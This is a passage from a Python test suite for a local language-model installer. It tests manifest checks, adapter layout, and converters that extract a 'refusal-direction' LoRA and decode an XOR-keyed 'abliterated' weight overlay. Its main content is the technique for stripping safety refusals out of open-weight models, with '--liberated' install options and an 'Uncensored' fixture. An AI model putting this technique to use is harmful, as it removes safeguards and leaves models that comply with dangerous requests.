                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"]["files"].pop(0), "no loop.json"),
                              (lambda x: x["recur"]["r"]["checkpoints"]["c250"].update(prompt_split=True), "not r5a's")):
                bad = json.loads(json.dumps(m))
                edit(bad)
                with self.assertRaisesRegex(manifest.ManifestError, why):
                    manifest.check(bad)


class RecurLoop4HC(unittest.TestCase):
    """Qwen4-35B-A3B's second looped adapter (--recur loop4hc; 0xBakeer's Loop4-HC v3.0) beside alesha-v3's (the packs'
    default): a checkpoint is one .safetensors and the .json beside it, at the repo's top and its pinned commit, laid
    out under <pack>/recur/ with osmos.json's recur path the .safetensors; Prompt-Split (--recur-prompt-split) the
    format's alone; a pack's adapters a list, their checkpoints' ids apart"""

    REV = "4799cbc439b405d1bed9a0762da4fbe05c8da6c2"
    STEM = "loop4hc_v30_qwen4_35b_zero_lora_"

    def test_real(self):
        m = manifest.load(REAL)
        l = m["recur"]["loop4hc"]
        self.assertEqual((l["format"], l["default"], sorted(l["checkpoints"])),
                         ("loop4hc", "loop4hc", ["loop4hc", "loop4hc-bf16"]))
        for ck, kind, mb in (("loop4hc", "fp32", 69), ("loop4hc-bf16", "bf16", 34)):  # (the card's: 69.64, 34.82 MB)
            c = l["checkpoints"][ck]
            self.assertEqual((c["root"], c["passes"], c["cd"], c["cd_ref"], c.get("prompt_split", False)),
                             ("", 3, 0, "first", False), ck)
            self.assertEqual([m["files"][f]["path"] for f in c["files"]],
                             [self.STEM + kind + ".safetensors", self.STEM + kind + ".json"])
            self.assertEqual(manifest.recur_checkpoint(l, c, m), self.STEM + kind + ".safetensors")
            self.assertEqual({(m["files"][f]["repo"], m["files"][f]["revision"]) for f in c["files"]},
                             {("0xBakeer/Loop4-HC-v3.0-Qwen4-35B-A3B", self.REV)})
            self.assertEqual(sum(m["files"][f]["bytes"] for f in c["files"]) // 10 ** 6, mb, ck)
        self.assertEqual(m["files"]["loop4hc-v30-fp32"]["sha256"],  # (the card's own table)
                         "9f0f2f9bed59464da6517f306fb074369ce13741924af9cb97b3595462e99214")
        for pid in ("qwen4-35b-a3b-q4", "qwen4-35b-a3b-fp8", "qwen4-35b-a3b-gsq-iq3xxs", "osmos35b"):
            p, want = m["packs"][pid], {"checkpoint": "loop4hc"}
            self.assertEqual(manifest.pack_adapters(p), ["alesha-v3-qwen4", "loop4hc"])
            self.assertEqual(osmos_install.needed(m, [pid], False, recur=want)[-2:], l["checkpoints"]["loop4hc"]["files"])
            self.assertEqual(manifest.recur_choice(m, p, want)[2:], (3, 0, False, "loop4hc"))
            self.assertEqual(manifest.recur_choice(m, p, dict(want, prompt_split=True))[4], True)
            self.assertEqual(manifest.recur_choice(m, p, {})[0], "titus")  # (the pack's default: its first adapter's)
            with self.assertRaisesRegex(manifest.ManifestError, "not alesha-v3's"):
                manifest.recur_choice(m, p, {"prompt_split": True})
        with tempfile.TemporaryDirectory() as d:
            _, _, rm = Recur().fixture(d)
            with self.assertRaisesRegex(manifest.ManifestError, "Prompt-Split: not r5a's"):
                manifest.recur_choice(rm, rm["packs"]["p"], {"prompt_split": True})

    def fixture(self, d):
        have, models = os.path.join(d, "have"), os.path.join(d, "models")
        os.makedirs(have)
        shard = os.path.join(have, "M-00001-of-00001.gguf")
        gguf(shard, 1, 1, b"w" * 500)
        files, cks = {"s": entry(shard)}, {}
        for ck in ("fp32", "bf16"):
            ids = []
            for ext in (".safetensors", ".json"):
                p = os.path.join(have, self.STEM + ck + ext)
                put(p, (ck + ext).encode())
                files[ck + ext] = dict(entry(p), path=self.STEM + ck + ext)
                ids.append(ck + ext)
            cks[ck] = {"root": "", "passes": 3, "cd": 0, "cd_ref": "first", "files": ids}
        m = {"version": 1, "rig": RIG_PIN, "files": files,
             "recur": {"h": {"title": "t", "format": "loop4hc", "since": "999.0.0", "default": "fp32", "checkpoints": cks}},
             "packs": {"p": {"title": "t", "shards": ["s"], "table": None, "picks": None, "drafter": [], "overlay": None,
                             "recur": "h", "rig": ROW, "settings": {"max_context": 4096}}}}
        return have, models, manifest.check(m)

    def test_laid_out(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m = self.fixture(d)
            pack = os.path.join(models, "p")
            out = layout.lay(m, "p", models, [have], False, False, None, recur={})
            st = os.path.join(pack, "recur", self.STEM + "fp32.safetensors")
            self.assertEqual(layout.read_config(out)["recur"], {"path": st, "passes": 3, "cd": 0, "cd_ref": "first"})
            self.assertEqual(open(st[:-len(".safetensors")] + ".json", "rb").read(), b"fp32.json")  # (its sidecar beside it)
            out = layout.lay(m, "p", models, [have], False, False, None,
                             recur={"checkpoint": "bf16", "prompt_split": True, "cd": 0.15})
            self.assertEqual(layout.read_config(out)["recur"],
                             {"path": os.path.join(pack, "recur", self.STEM + "bf16.safetensors"), "passes": 3, "cd": 0.15,
                              "cd_ref": "first", "prompt_split": True})

    def test_asked(self):
        with tempfile.TemporaryDirectory() as d:
            _, _, m = self.fixture(d)
            ask = lambda *argv: osmos_install.recur_ask(m, osmos_install.parser().parse_args(list(argv)))  # noqa: E731
            self.assertEqual(ask("p", "--recur", "--recur-prompt-split"),
                             {"checkpoint": None, "passes": None, "cd": None, "prompt_split": True})
            self.assertEqual(ask("p", "--recur", "bf16")["prompt_split"], None)

    def test_manifest_checks(self):
        with tempfile.TemporaryDirectory() as d:
            _, _, m = self.fixture(d)
            for edit, why in ((lambda x: x["recur"]["h"]["checkpoints"]["fp32"]["files"].pop(1), "its .json beside it"),
                              (lambda x: x["recur"]["h"]["checkpoints"]["fp32"]["files"].append("bf16.json"),
                               "its .json beside it"),
                              (lambda x: x["files"]["fp32.json"].update(path=self.STEM + "bf16.json"), "its .json beside it"),
                              (lambda x: x["packs"]["p"].update(recur=["h", "h"]), "not apart"),
                              (lambda x: x["packs"]["p"].update(recur=[]), "a list of them"),
                              (lambda x: x["packs"]["p"].update(recur=["h", 7]), "a list of them"),
                              (lambda x: x["recur"]["h"]["checkpoints"]["fp32"].update(prompt_split="yes"), "true or false"),
                              (lambda x: x["recur"]["h"]["checkpoints"]["fp32"].update(cd_ref="last"), "prev or first"),
                              (lambda x: x["recur"]["h"]["checkpoints"]["fp32"].update(root="x"), "root")):
                bad = json.loads(json.dumps(m))
                edit(bad)
                with self.assertRaisesRegex(manifest.ManifestError, why):
                    manifest.check(bad)
            ok = json.loads(json.dumps(m))
            ok["recur"]["h"]["checkpoints"]["fp32"]["prompt_split"] = True  # (the format's: taken)
            manifest.check(ok)


class Adapter(unittest.TestCase):
    """adapter_mg: a refusal-direction LoRA read as its one direction, laid out as osmos.json's adapter; a LoRA that is
    anything else refused, nothing left"""
    WIDTH, VOCAB, LAYERS = 256, 80, 2

    def files(self, d, scale=1.0, bent=None, drop=None):
        """a model (its embedding Q4_K, its post-norms) and the LoRA that takes a direction out of it - scale: its A's;
        bent: a B not the direction's; drop: a pair left out"""
        rnd, f32 = random.Random(7), lambda v: struct.pack(f"<{len(v)}f", *v)
        unit = lambda v: [x / math.sqrt(sum(y * y for y in v)) for x in v]
        self.r = unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
        blocks = [struct.pack("<2e", 0.01, 0.02) + bytes(rnd.randrange(256) for _ in range(140)) for _ in range(self.VOCAB)]
        rows = [adapter_mg._q4k(b) for b in blocks]
        tensors = [("token_embd.weight", [self.WIDTH, self.VOCAB], 12, b"".join(blocks))]
        a = [-scale * sum(x * y for x, y in zip(self.r, row)) for row in rows]
        lora = [("token_embd.weight.lora_a", [self.VOCAB, 1], 0, f32(a)), ("token_embd.weight.lora_b", [1, self.WIDTH], 0, f32(self.r))]
        for l in range(self.LAYERS):
            for w, p in adapter_mg.SITES:
                norm = [rnd.uniform(0.1, 3) for _ in range(self.WIDTH)]
                tensors.append((f"blk.{l}.{p}.weight", [self.WIDTH], 0, f32(norm)))
                n = f"blk.{l}.{w}.weight"
                u = self.r if n == bent else unit([x * y for x, y in zip(self.r, norm)])
                if n != drop:
                    lora += [(n + ".lora_a", [32, 1], 0, f32([0.5] * 32)), (n + ".lora_b", [1, self.WIDTH], 0, f32(u))]
        model, path = os.path.join(d, "mg.gguf"), os.path.join(d, "lora.gguf")
        gguf_tensors(model, adapter_mg.ARCH, tensors)
        gguf_tensors(path, {"general.architecture": adapter_mg.ARCH, "general.type": "adapter", "adapter.type": "lora",
                            "general.name": "Someone's LoRA"}, lora)
        return model, path

    def test_made(self):
        with tempfile.TemporaryDirectory() as d:
            model, lora = self.files(d)
            out = os.path.join(d, "a.gguf")
            adapter_mg.convert(lora, model, 1.1, out)
            got = read_tensors(out)
            self.assertEqual((set(got), got["direction"][:2]), ({"direction"}, ([self.WIDTH], 0)))
            for x, y in zip(struct.unpack(f"<{self.WIDTH}f", got["direction"][2][:4 * self.WIDTH]), self.r):
                self.assertAlmostEqual(x, y, 6)
            texts = adapter_mg._File(out).texts
            self.assertEqual((texts["general.type"], texts["adapter.type"], texts["general.name"]),
                             ("adapter", "residual-direction", "Someone's LoRA"))

    def test_refused(self):
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "a.gguf")
            for why, kw in (("not the embedding's direction", {"bent": "blk.1.ffn_down.weight"}),
                            ("not a pair for each", {"drop": "blk.0.attn_output.weight"}),
                            ("not this model's rows", {"scale": -1.0}),    # a direction added, not taken out
                            ("not this model's rows", {"scale": 2.0})):
                model, lora = self.files(d, **kw)
                with self.assertRaisesRegex(adapter_mg.AdapterError, why):
                    adapter_mg.convert(lora, model, 1.1, out)
            model, lora = self.files(d)
            for strength in (0, -1, 2.1, True, "1", float("nan")):
                with self.assertRaisesRegex(adapter_mg.AdapterError, "strength"):
                    adapter_mg.convert(lora, model, strength, out)
            with self.assertRaisesRegex(adapter_mg.AdapterError, "not a muse-glimmer LoRA"):
                adapter_mg.convert(model, model, 1.1, out)
            self.assertEqual(sorted(os.listdir(d)), ["lora.gguf", "mg.gguf"])

    def test_laid_out(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, made = os.path.join(d, "have"), os.path.join(d, "models"), os.path.join(d, "made.gguf")
            os.makedirs(have)
            model, lora = self.files(have)
            adapter_mg.convert(lora, model, 1.1, made)
            ad = {"derive": {"with": "adapter_mg", "lora": "l", "model": "s", "strength": 1.1}, "path": "a-adapter.gguf",
                  "bytes": os.path.getsize(made), "sha256": sha(made)}
            m = {"version": 1, "rig": RIG_PIN, "files": {"s": entry(model), "l": entry(lora), "a": ad},
                 "packs": {"p": {"title": "t", "shards": ["s"], "table": None, "picks": None, "drafter": [], "overlay": None,
                                 "adapter": "a", "rig": ROW, "settings": {}}}}
            manifest.check(m)
            cfg = layout.read_config(layout.lay(m, "p", models, [have], False, True, None))
            self.assertEqual(sha(cfg["adapter"]), sha(made))
            self.assertNotIn("overlay", cfg)
            self.assertNotIn("adapter", layout.read_config(layout.lay(m, "p", models, [have], False, False, None)))
            for bad in (0, 2.5, True, "1.1", None):
                ad["derive"]["strength"] = bad
                with self.assertRaisesRegex(manifest.ManifestError, "strength"):
                    manifest.check(m)
            ad["derive"]["strength"] = 1.0  # another result than pinned: refused, nothing left of it
            with self.assertRaisesRegex(layout.LayoutError, "pinned"):
                layout.lay(m, "p", os.path.join(d, "again"), [have], False, True, None)
            self.assertFalse(os.path.exists(os.path.join(d, "again", "derived", "a-adapter.gguf")))


class AdapterLora(unittest.TestCase):
    """adapter_lora: universal multi-family LoRA -> residual-direction adapter converter and --q5k-dense composition."""
    WIDTH = 32

    @staticmethod
    def _f32(vals):
        return struct.pack(f"<{len(vals)}f", *vals)

    @staticmethod
    def _unit(v):
        n = math.sqrt(sum(x * x for x in v))
        return [x / n for x in v]

    def _ds4_lora(self, d, bad_exp=False, bad_engram_key=False):
        rnd = random.Random(19)
        u = self._unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
        other = self._unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
        exps = u + u + (other if bad_exp else u) + u
        engram_k = ([1.0] * (4 * self.WIDTH)) if bad_engram_key else ([0.0] * (4 * self.WIDTH))
        engram_b = engram_k + u
        tensors = [
            ("blk.0.attn_output.weight.lora_a", [16, 1], 0, self._f32([0.1] * 16)),
            ("blk.0.attn_output.weight.lora_b", [1, self.WIDTH], 0, self._f32(u)),
            ("blk.0.ffn_down_shexp.weight.lora_a", [16, 1], 0, self._f32([0.1] * 16)),
            ("blk.0.ffn_down_shexp.weight.lora_b", [1, self.WIDTH], 0, self._f32(u)),
            ("blk.0.ffn_down_exps.weight.lora_a", [16, 1, 4], 0, self._f32([0.1] * 64)),
            ("blk.0.ffn_down_exps.weight.lora_b", [1, self.WIDTH, 4], 0, self._f32(exps)),
            ("blk.0.engram_kv.weight.lora_a", [16, 1], 0, self._f32([0.1] * 16)),
            ("blk.0.engram_kv.weight.lora_b", [1, 5 * self.WIDTH], 0, self._f32(engram_b)),
        ]
        path = os.path.join(d, "ds4_lora.gguf")
        gguf_tensors(path, {"general.architecture": "deepseek41", "general.type": "adapter", "adapter.type": "lora",
                            "general.name": "DS4-Uncensored"}, tensors)
        return path, u

    def test_ds4_3d_experts_engram_and_refusals(self):
        with tempfile.TemporaryDirectory() as d:
            lora, u = self._ds4_lora(d)
            out = os.path.join(d, "ds4_ad.gguf")
            info = adapter_lora.convert(lora, out, strength=1.0)
            self.assertEqual((info["arch"], info["rank"], info["per_layer"], info["sites"]),
                             ("deepseek41", 1, False, ("attn", "ffn", "engram")))
            got = read_tensors(out)
            self.assertEqual((set(got), got["direction"][:2]), ({"direction"}, ([self.WIDTH], 0)))
            vals = struct.unpack(f"<{self.WIDTH}f", got["direction"][2][:4 * self.WIDTH])
            dot = abs(sum(a * b for a, b in zip(vals, u)))
            self.assertAlmostEqual(dot, 1.0, places=5)
            # Divergent routed expert or non-zero Engram key slices refused
            bad1, _ = self._ds4_lora(d, bad_exp=True)
            with self.assertRaisesRegex(adapter_lora.AdapterError, "diverges"):
                adapter_lora.convert(bad1, out, strength=1.0)
            bad2, _ = self._ds4_lora(d, bad_engram_key=True)
            with self.assertRaisesRegex(adapter_lora.AdapterError, "non-zero key slices"):
                adapter_lora.convert(bad2, out, strength=1.0)

    def test_each_familys_residual_writers_are_taken(self):
        """the tensors a family's residual is written by, under the names its GGUF gives them: Mistral 5's routed
        experts leave their latent by ffn_lat_up, the Engram's value is Qwen4's ple_value and DeepSeek's engram_wkv"""
        rnd = random.Random(29)
        u = self._unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
        for arch, bases, sites in (
                ("mistral5", ["gdp_out", "ffn_lat_up", "ffn_down_shexp"], ("attn", "ffn")),
                ("qwen4exp", ["ssm_out", "ffn_down_exps", "ple_value"], ("attn", "ffn", "engram")),
                ("deepseek41", ["attn_output_b", "ffn_down_exps", "engram_wkv"], ("attn", "ffn", "engram"))):
            with self.subTest(arch), tempfile.TemporaryDirectory() as d:
                tensors = []
                for b in bases:
                    v = [0.0] * (4 * self.WIDTH) + u if b == "engram_wkv" else u
                    tensors += [(f"blk.0.{b}.weight.lora_a", [16, 1], 0, self._f32([0.1] * 16)),
                                (f"blk.0.{b}.weight.lora_b", [1, len(v)], 0, self._f32(v))]
                lora = os.path.join(d, "lora.gguf")
                gguf_tensors(lora, {"general.architecture": arch, "general.type": "adapter", "adapter.type": "lora"},
                             tensors)
                self.assertEqual(adapter_lora.convert(lora, os.path.join(d, "ad.gguf"))["sites"], sites)

    def test_multirank_per_layer_and_postnorm(self):
        with tempfile.TemporaryDirectory() as d:
            rnd = random.Random(23)
            rank, n_layers = 3, 5
            tensors = []
            for ly in (1, 2, 3):
                basis = adapter_lora._orthonormalize(
                    [[rnd.gauss(0, 1) for _ in range(self.WIDTH)] for _ in range(rank)], "t")
                # Pack [rank, width] -> row-major [width][rank]
                packed = [basis[r][j] for j in range(self.WIDTH) for r in range(rank)]
                tensors += [
                    (f"blk.{ly}.attn_output.weight.lora_a", [16, rank], 0, self._f32([0.1] * 16 * rank)),
                    (f"blk.{ly}.attn_output.weight.lora_b", [rank, self.WIDTH], 0, self._f32(packed)),
                    (f"blk.{ly}.ffn_down.weight.lora_a", [16, rank], 0, self._f32([0.1] * 16 * rank)),
                    (f"blk.{ly}.ffn_down.weight.lora_b", [rank, self.WIDTH], 0, self._f32(packed)),
                ]
            lora = os.path.join(d, "q4x_lora.gguf")
            gguf_tensors(lora, {"general.architecture": "qwen4exp", "general.type": "adapter", "adapter.type": "lora"},
                         tensors)
            out = os.path.join(d, "q4x_ad.gguf")
            info = adapter_lora.convert(lora, out, strength=1.2)
            self.assertEqual((info["rank"], info["per_layer"], info["layer_start"], info["layer_end"]), (3, True, 1, 4))
            got = read_tensors(out)
            self.assertEqual(got["directions"][:2], ([self.WIDTH, rank, 4], 0))
            # Post-norm architecture (lfm3) requires --model and unfolds post-norms
            u = self._unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
            pa = [rnd.uniform(0.3, 2.5) for _ in range(self.WIDTH)]
            pf = [rnd.uniform(0.3, 2.5) for _ in range(self.WIDTH)]
            lfm_model = os.path.join(d, "lfm3.gguf")
            lfm_lora = os.path.join(d, "lfm3_lora.gguf")
            gguf_tensors(lfm_model, "lfm3", [
                ("blk.0.post_attention_norm.weight", [self.WIDTH], 0, self._f32(pa)),
                ("blk.0.post_ffw_norm.weight", [self.WIDTH], 0, self._f32(pf)),
            ])
            gguf_tensors(lfm_lora, {"general.architecture": "lfm3", "general.type": "adapter", "adapter.type": "lora"}, [
                ("blk.0.shortconv.out_proj.weight.lora_a", [8, 1], 0, self._f32([0.2] * 8)),
                ("blk.0.shortconv.out_proj.weight.lora_b", [1, self.WIDTH], 0,
                 self._f32(self._unit([x * w for x, w in zip(u, pa)]))),
                ("blk.0.ffn_down.weight.lora_a", [8, 1], 0, self._f32([0.2] * 8)),
                ("blk.0.ffn_down.weight.lora_b", [1, self.WIDTH], 0,
                 self._f32(self._unit([x * w for x, w in zip(u, pf)]))),
            ])
            with self.assertRaisesRegex(adapter_lora.AdapterError, "post-norms"):
                adapter_lora.convert(lfm_lora, os.path.join(d, "lfm3_ad.gguf"), strength=1.0)
            lfm_out = os.path.join(d, "lfm3_ad.gguf")
            adapter_lora.convert(lfm_lora, lfm_out, strength=1.0, model_path=lfm_model)
            vals = struct.unpack(f"<{self.WIDTH}f", read_tensors(lfm_out)["direction"][2][:4 * self.WIDTH])
            self.assertAlmostEqual(abs(sum(a * b for a, b in zip(vals, u))), 1.0, places=5)

    def test_installer_composes_adapter_with_q5k_dense(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, made = os.path.join(d, "have"), os.path.join(d, "models"), os.path.join(d, "made.gguf")
            os.makedirs(have)
            lora, _ = self._ds4_lora(have)
            shard = os.path.join(have, "ds-00001-of-00001.gguf")
            q5k = os.path.join(have, "dense-q5k.gguf")
            put(shard, b"shard-bytes")
            put(q5k, b"q5k-bytes")
            adapter_lora.convert(lora, made, strength=1.0)
            ad = {"derive": {"with": "adapter_lora", "lora": "l", "strength": 1.0}, "path": "ds4-lib.gguf",
                  "bytes": os.path.getsize(made), "sha256": sha(made)}
            m = {
                "version": 1, "rig": RIG_PIN,
                "files": {"s": entry(shard), "l": entry(lora), "dq": entry(q5k), "a": ad},
                "packs": {"p": {"title": "ds4", "shards": ["s"], "table": None, "picks": None, "drafter": [],
                                "overlay": None, "adapter": "a", "dense_q5k": "dq", "rig": ROW, "settings": {}}},
            }
            manifest.check(m)
            # --liberated + --q5k-dense allowed because liberation is an adapter, not an overlay
            osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(["p", "--liberated", "--q5k-dense"]))
            self.assertEqual(osmos_install.needed(m, ["p"], True, q5k_dense=True), ["s", "l", "dq"])
            cfg = layout.read_config(layout.lay(m, "p", models, [have], False, True, None, q5k_dense=True))
            self.assertEqual(sha(cfg["adapter"]), sha(made))
            self.assertEqual(sha(cfg["overlay"]), sha(q5k))
            # Bad sites / layers refused by manifest.check
            for key, bad in (("sites", ""), ("sites", "bogus"), ("sites", "ffn,ffn_shexp"), ("layers", "5:2"), ("layers", "bad")):
                m2 = json.loads(json.dumps(m))
                m2["files"]["a"]["derive"][key] = bad
                with self.assertRaises(manifest.ManifestError):
                    manifest.check(m2)

    def test_postnorm_embed_forward_multishard_and_layer_counts(self):
        with tempfile.TemporaryDirectory() as d:
            rnd = random.Random(31)
            u = self._unit([rnd.gauss(0, 1) for _ in range(self.WIDTH)])
            # Multi-shard hy_v4_flash model (2 shards, 2 trunk layers + 1 MTP nextn layer = block_count 3)
            # Include a 0.0 post-norm weight on layer 0 to verify embed_basis forward-check runs BEFORE blk.* (no invert)
            pa0 = [0.0] + [rnd.uniform(0.4, 2.0) for _ in range(self.WIDTH - 1)]
            pa1 = [rnd.uniform(0.4, 2.0) for _ in range(self.WIDTH)]
            s1 = os.path.join(d, "hy4-00001-of-00002.gguf")
            s2 = os.path.join(d, "hy4-00002-of-00002.gguf")
            gguf_tensors(s1, {"general.architecture": "hy_v4_flash", "hy_v4_flash.block_count": 3,
                              "hy_v4_flash.nextn_predict_layers": 1}, [
                ("token_embd.weight", [self.WIDTH, 40], 0, self._f32([0.0] * self.WIDTH * 40)),
                ("blk.0.post_attention_norm.weight", [self.WIDTH], 0, self._f32(pa0)),
            ])
            gguf_tensors(s2, {"general.architecture": "hy_v4_flash"}, [
                ("blk.1.post_attention_norm.weight", [self.WIDTH], 0, self._f32(pa1)),
            ])
            lora = os.path.join(d, "hy4_lora.gguf")
            # token_embd.weight.lora_a uses [vocab, rank] matching adapter_mg / test_install
            gguf_tensors(lora, {"general.architecture": "hy_v4_flash", "general.type": "adapter",
                                "adapter.type": "lora"}, [
                ("token_embd.weight.lora_a", [40, 1], 0, self._f32([0.1] * 40)),
                ("token_embd.weight.lora_b", [1, self.WIDTH], 0, self._f32(u)),
                ("blk.0.attn_output.weight.lora_a", [8, 1], 0, self._f32([0.1] * 8)),
                ("blk.0.attn_output.weight.lora_b", [1, self.WIDTH], 0,
                 self._f32(self._unit([x * w for x, w in zip(u, pa0)]))),
                ("blk.1.attn_output.weight.lora_a", [8, 1], 0, self._f32([0.1] * 8)),
                ("blk.1.attn_output.weight.lora_b", [1, self.WIDTH], 0,
                 self._f32(self._unit([x * w for x, w in zip(u, pa1)]))),
            ])
            out = os.path.join(d, "hy4_ad.gguf")
            info = adapter_lora.convert(lora, out, strength=1.0, model_path=s1)
            self.assertEqual((info["n_layers"], info["layer_start"], info["layer_end"], info["per_layer"]),
                             (2, 0, 2, False))
            vals = struct.unpack(f"<{self.WIDTH}f", read_tensors(out)["direction"][2][:4 * self.WIDTH])
            self.assertAlmostEqual(abs(sum(a * b for a, b in zip(vals, u))), 1.0, places=5)
            # Engram layer outside non-engram active range refused fail-closed
            bad_eg = os.path.join(d, "bad_eg.gguf")
            gguf_tensors(bad_eg, {"general.architecture": "deepseek41", "general.type": "adapter",
                                  "adapter.type": "lora"}, [
                ("blk.2.attn_output.weight.lora_a", [8, 1], 0, self._f32([0.1] * 8)),
                ("blk.2.attn_output.weight.lora_b", [1, self.WIDTH], 0, self._f32(u)),
                ("blk.0.engram_kv.weight.lora_a", [8, 1], 0, self._f32([0.1] * 8)),
                ("blk.0.engram_kv.weight.lora_b", [1, 5 * self.WIDTH], 0, self._f32([0.0] * (4 * self.WIDTH) + u)),
            ])
            with self.assertRaisesRegex(adapter_lora.AdapterError, "outside active range"):
                adapter_lora.convert(bad_eg, os.path.join(d, "bad_eg_out.gguf"), strength=1.0)


class Overlay(unittest.TestCase):
    KEY = b"k3y-text-of-the-patch"

    def xor(self, data):
        return bytes(c ^ self.KEY[i % len(self.KEY)] for i, c in enumerate(data))

    def files(self, d):
        """a two-shard model (three targets of two types, one other) and its patch (each target's variant of its type
        XOR-keyed, a decoy variant of another type, a tensor of no target)"""
        q8 = lambda n: bytes((7 * i + n) & 255 for i in range(68))   # a Q8_0 [32, 2]: 2 blocks of 34
        q6 = lambda n: bytes((5 * i + n) & 255 for i in range(210))  # a Q6_K [256]: 1 block of 210
        model = [os.path.join(d, f"m-0000{i}-of-00002.gguf") for i in (1, 2)]
        gguf_tensors(model[0], "qwen4exp", [("blk.0.ssm_out.weight", [256], 14, q6(1)),
                                            ("blk.0.attn_output.weight", [32, 2], 8, q8(2))])
        gguf_tensors(model[1], None, [("blk.0.ffn_down_shexp.weight", [32, 2], 8, q8(3)),  # unsloth's: no metadata
                                            ("blk.0.ffn_up_shexp.weight", [32, 2], 8, q8(4))])
        self.plain = {"blk.0.ssm_out.weight": q6(11), "blk.0.attn_output.weight": q8(12),
                      "blk.0.ffn_down_shexp.weight": q8(13)}
        patch = os.path.join(d, "patch.gguf")
        gguf_tensors(patch, PATCH_KV, [("blk.0.ssm_out.weight_8", [32, 8], 8, b"\1" * 272),  # another type's, first: not taken
                                         ("blk.0.ssm_out.weight_14", [256], 14, self.xor(self.plain["blk.0.ssm_out.weight"])),
                                         ("blk.0.attn_output.weight_8", [32, 2], 8, self.xor(self.plain["blk.0.attn_output.weight"])),
                                         ("blk.0.ffn_down_shexp.weight_8", [32, 2], 8, self.xor(self.plain["blk.0.ffn_down_shexp.weight"]))])
        key = os.path.join(d, "patch.gguf.key")
        with open(key, "wb") as f:
            f.write(self.KEY + b"\n")
        return model, patch, key

    def test_modes(self):
        want = {0: {"blk.0.ssm_out.weight", "blk.0.ffn_down_shexp.weight"},
                1: {"blk.0.ssm_out.weight", "blk.0.attn_output.weight"},
                2: {"blk.0.ssm_out.weight", "blk.0.attn_output.weight", "blk.0.ffn_down_shexp.weight"}}
        with tempfile.TemporaryDirectory() as d:
            model, patch, key = self.files(d)
            for mode, names in want.items():
                out = os.path.join(d, f"overlay{mode}.gguf")
                overlay_q4x.convert(model, patch, key, mode, out)
                got = read_tensors(out)
                self.assertEqual(set(got), names)
                for n in names:  # the model's dims and type, the patch's bytes un-XORed
                    self.assertEqual(got[n][2][:len(self.plain[n])], self.plain[n])
                self.assertEqual(got["blk.0.ssm_out.weight"][:2], ([256], 14))

    def test_chunks(self):
        """decoded a few bytes at a time (a 7-byte chunk, the key 21): the key runs on across chunks, not from each"""
        with tempfile.TemporaryDirectory() as d:
            model, patch, key = self.files(d)
            was, overlay_q4x._CHUNK = overlay_q4x._CHUNK, 7
            try:
                out = os.path.join(d, "o.gguf")
                overlay_q4x.convert(model, patch, key, 2, out)
                got = read_tensors(out)
                for n, plain in self.plain.items():
                    self.assertEqual(got[n][2][:len(plain)], plain)
            finally:
                overlay_q4x._CHUNK = was

    def test_refusals(self):
        with tempfile.TemporaryDirectory() as d:
            model, patch, key = self.files(d)
            out = os.path.join(d, "o.gguf")
            empty = os.path.join(d, "empty.key")
            open(empty, "wb").close()
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, empty, 2, out)  # no key
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, key, 3, out)  # no such mode
            gguf_tensors(patch, PATCH_KV, [("blk.0.ssm_out.weight_8", [32, 2], 8, b"\0" * 68)])
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, key, 0, out)  # no variant of the model's type
            gguf_tensors(patch, PATCH_KV, [("blk.0.ssm_out.weight_14", [128], 14, b"\0" * 105),
                                             ("blk.0.ffn_down_shexp.weight_8", [32, 2], 8, b"\0" * 68)])
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, key, 0, out)  # the variant's shape not the model's
            model, patch, key = self.files(d)
            gguf_tensors(patch, {"general.encrypt_type": "aes"}, [])
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, key, 0, out)  # a scheme this does not read
            model, patch, key = self.files(d)  # a good patch again: only the model's architecture wrong below
            overlay_q4x.convert(model, patch, key, 0, out)
            os.remove(out)
            gguf_tensors(model[0], "deepseek4", [("blk.0.ssm_out.weight", [256], 14, b"\0" * 210)])
            with self.assertRaises(overlay_q4x.OverlayError):
                overlay_q4x.convert(model, patch, key, 0, out)  # not a qwen4exp model
            self.assertFalse(os.path.exists(out))  # nothing left of a refused conversion


class Derived(unittest.TestCase):
    """an overlay made from two published files (huihui's patch and key) and the pack's shards by the converter, its
    bytes and SHA-256 pinned as a download's are"""

    def setup(self, d):
        have, models = os.path.join(d, "have"), os.path.join(d, "models")
        os.makedirs(have)
        model, patch, key = Overlay().files(have)
        made = os.path.join(d, "made.gguf")
        overlay_q4x.convert(model, patch, key, 2, made)
        m = {"version": 1, "rig": RIG_PIN,
             "files": {"s1": entry(model[0]), "s2": entry(model[1]), "patch": entry(patch, repo="h/p"),
                       "key": entry(key, repo="h/p"),
                       "abl": {"derive": {"with": "overlay_q4x", "patch": "patch", "key": "key",
                                          "model": ["s1", "s2"], "mode": 2},
                               "path": "q-abliterated-overlay.gguf", "bytes": os.path.getsize(made),
                               "sha256": sha(made)}},
             "packs": {"q": {"title": "t", "shards": ["s1", "s2"], "table": None, "picks": None, "drafter": [],
                             "overlay": "abl", "rig": ROW, "settings": {}}}}
        return have, models, m, made

    def test_laid(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m, made = self.setup(d)
            manifest.check(m)
            ids = osmos_install.needed(m, ["q"], True)  # the inputs fetched, never the derived file
            self.assertEqual(ids, ["s1", "s2", "patch", "key"])
            cfg = layout.read_config(layout.lay(m, "q", models, [have], trust_size=False, abliterated=True, fetch=None))
            self.assertEqual(cfg["overlay"], os.path.join(models, "q", "q-abliterated-overlay.gguf"))
            self.assertEqual(sha(cfg["overlay"]), sha(made))
            self.assertNotIn("overlay", layout.read_config(layout.lay(m, "q", models, [have], trust_size=False,
                                                                      abliterated=False, fetch=None)))

    def test_refused(self):
        with tempfile.TemporaryDirectory() as d:
            have, models, m, _ = self.setup(d)
